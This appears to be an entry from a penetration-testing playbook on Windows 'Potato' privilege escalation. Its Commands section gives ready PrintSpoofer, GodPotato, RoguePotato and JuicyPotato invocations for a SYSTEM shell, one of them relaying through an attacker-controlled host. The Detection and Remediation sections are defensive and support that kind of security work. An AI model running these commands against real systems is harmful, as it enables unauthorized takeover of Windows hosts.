---
id: PE-SEIMPERSONATE-POTATO
title: "SeImpersonatePrivilege Abuse (Potato Attacks)"
category: privilege-escalation
attack: ["T1134.001"]
platforms: ["windows"]
tags: ["windows", "potato", "seimpersonate", "token"]
tools: ["printspoofer", "godpotato", "juicypotato", "roguepotato"]
risk: high
---
# SeImpersonatePrivilege Abuse (Potato Attacks)

> **ATT&CK:** T1134.001 · **Category:** Privilege Escalation · **Platforms:** windows · **OPSEC risk:** high

## Overview

Service accounts (IIS AppPool, MSSQL, etc.) commonly hold SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege, which allow a process to impersonate the security context of another token. 'Potato' tools coerce a privileged SYSTEM process to authenticate to an attacker-controlled named pipe or DCOM endpoint, capture its token, and impersonate it to run commands as SYSTEM. This is the standard escalation after landing a shell as a Windows service account.

## Commands

```bash
# Confirm SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege is present and enabled.
whoami /priv
# Abuse spooler named-pipe impersonation for an interactive SYSTEM shell (Win10/Server 2016-2019).
PrintSpoofer64.exe -i -c cmd.exe
# DCOM/OXID-based impersonation covering Server 2012R2-2022 and Win8-11 (pick the matching .NET build).
GodPotato-NET4.exe -cmd "cmd /c whoami"
# Updated JuicyPotato using a remote OXID resolver relay on <LHOST>.
RoguePotato.exe -r <LHOST> -e "C:\Windows\System32\cmd.exe" -l 9999
# Legacy DCOM token impersonation for older, unpatched targets.
JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c <CMD>" -t * -c {<CLSID>}
```

## Detection & OPSEC

Potato techniques are noisy and well-signatured by EDR. They create local named pipes (Sysmon Event ID 17/18) and trigger DCOM/RPC activity, and the impersonation produces Security events 4624 (type 3) and 4672 (special privileges assigned) followed by a SYSTEM process whose parent is a service account. RoguePotato's external OXID resolver generates outbound traffic to the attacker on 135/9999. Process trees showing a service-account binary spawning cmd/powershell as SYSTEM are a high-fidelity alert.

## Remediation

Remove SeImpersonatePrivilege/SeAssignPrimaryTokenPrivilege from service accounts that do not require it and run services under least-privilege (virtual/managed) accounts. Keep hosts patched (DCOM/OXID hardening mitigates RoguePotato; spooler fixes affect PrintSpoofer vectors) and disable the Print Spooler where unneeded. Monitor for anomalous named-pipe impersonation, 4672 on service accounts, and SYSTEM children of IIS/MSSQL processes; enable Sysmon pipe logging and modern EDR.

## References

- https://attack.mitre.org/techniques/T1134/001/
- https://github.com/itm4n/PrintSpoofer
- https://jlajara.gitlab.io/Potatoes_Windows_Privesc

